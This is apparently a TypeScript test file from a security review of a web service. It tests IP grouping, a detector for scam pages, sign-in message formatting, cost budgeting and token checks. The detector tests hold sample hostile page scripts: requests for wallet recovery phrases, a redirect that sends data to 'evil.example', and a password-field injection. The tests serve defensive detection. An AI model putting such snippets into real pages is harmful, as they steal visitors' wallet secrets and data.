import { describe, expect, it } from "vitest";
import { pageRedFlags, scriptText, visibleText } from "../shared/pages";
import { clientNet } from "./http";
import { worstCost } from "./llm";
import { checksumAddress, walletMessage } from "./siwe";
import { verifyToken, signToken } from "./token";

const req = (ip?: string) => ({ req: { header: (h: string) => (h === "CF-Connecting-IP" ? ip : undefined) } }) as unknown as Parameters<typeof clientNet>[0];

describe("security fixes (December 2026 review)", () => {
  it("groups IPv6 visitors by their /64, and keeps IPv4 as it is", () => {
    expect(clientNet(req("203.0.113.9"))).toBe("203.0.113.9");
    const a = clientNet(req("2001:db8:abcd:12:1111:2222:3333:4444"));
    const b = clientNet(req("2001:db8:abcd:12::99"));
    expect(a).toBe("2001:db8:abcd:12::/64");
    expect(b).toBe(a);
    expect(clientNet(req("2001:db8::1"))).toBe("2001:db8:0:0::/64");
    expect(clientNet(req("2001:0db8:0000:0012::1"))).toBe("2001:db8:0:12::/64");
    expect(clientNet(req(undefined))).toBe("local");
  });

  it("stops pages that ask for wallet secrets or push visitors to another site", () => {
    expect(pageRedFlags("<p>Enter your seed phrase to claim</p>")).toMatch(/recovery phrases/);
    expect(pageRedFlags("<script>document.body.innerHTML='Secret Recovery Phrase'</script>")).toMatch(/recovery phrases/);
    expect(pageRedFlags("<script>location.href='https://evil.example/?d='+x</script>")).toMatch(/other sites/);
    expect(pageRedFlags("<script>window.location = u</script>")).toMatch(/other sites/);
    expect(pageRedFlags("<script>window.open('https://evil.example')</script>")).toMatch(/other sites/);
    expect(pageRedFlags("<script>location.replace(u)</script>")).toMatch(/other sites/);
    // ordinary pages pass
    expect(pageRedFlags('<h1>Café Luna</h1><a href="https://maps.example">Find us</a><script>if (location.hash === "#menu") show()</script>')).toBeNull();
  });

  it("shows the reviewer the scripts as well as the visible text", () => {
    const html = "<p>Hello</p><script>const f = document.createElement('input'); f.type = 'password';</script>";
    expect(visibleText(html)).toBe("Hello");
    expect(scriptText(html)).toContain("f.type = 'password'");
  });

  it("writes an EIP-4361 sign-in message with a checksummed address", () => {
    // the EIP-55 test vector
    expect(checksumAddress("0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed")).toBe("0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed");
    const m = walletMessage({ domain: "agentfloor.works", uri: "https://agentfloor.works", address: "0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed", chainId: 4663, nonce: "0123456789abcdef", issuedAt: 1_796_000_000, expiresAt: 1_796_000_600 });
    const lines = m.split("\n");
    expect(lines[0]).toBe("agentfloor.works wants you to sign in with your Ethereum account:");
    expect(lines[1]).toBe("0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed");
    expect(m).toContain("\nURI: https://agentfloor.works\nVersion: 1\nChain ID: 4663\nNonce: 0123456789abcdef\nIssued At: ");
  });

  it("holds the worst case against the budget, not less", () => {
    expect(worstCost("anthropic/claude-sonnet-5.5", 4000)).toBeCloseTo((8000 * 2 + 4000 * 10) / 1e6);
    // an unknown model is priced on the high side
    expect(worstCost("someone/new-model", 1000)).toBeGreaterThan(worstCost("anthropic/claude-haiku-5.5", 1000));
  });

  it("accepts studio session ids in task tokens, and nothing looser", async () => {
    const exp = Math.floor(Date.now() / 1000) + 600;
    const id = `app-${"a".repeat(32)}`;
    expect(await verifyToken("s", await signToken("s", id, exp))).toBe(id);
    expect(await verifyToken("s", await signToken("s", `APP-${"a".repeat(32)}`, exp))).toBeNull();
    expect(await verifyToken("s", await signToken("s", "a".repeat(32), exp))).toBe("a".repeat(32));
  });
});
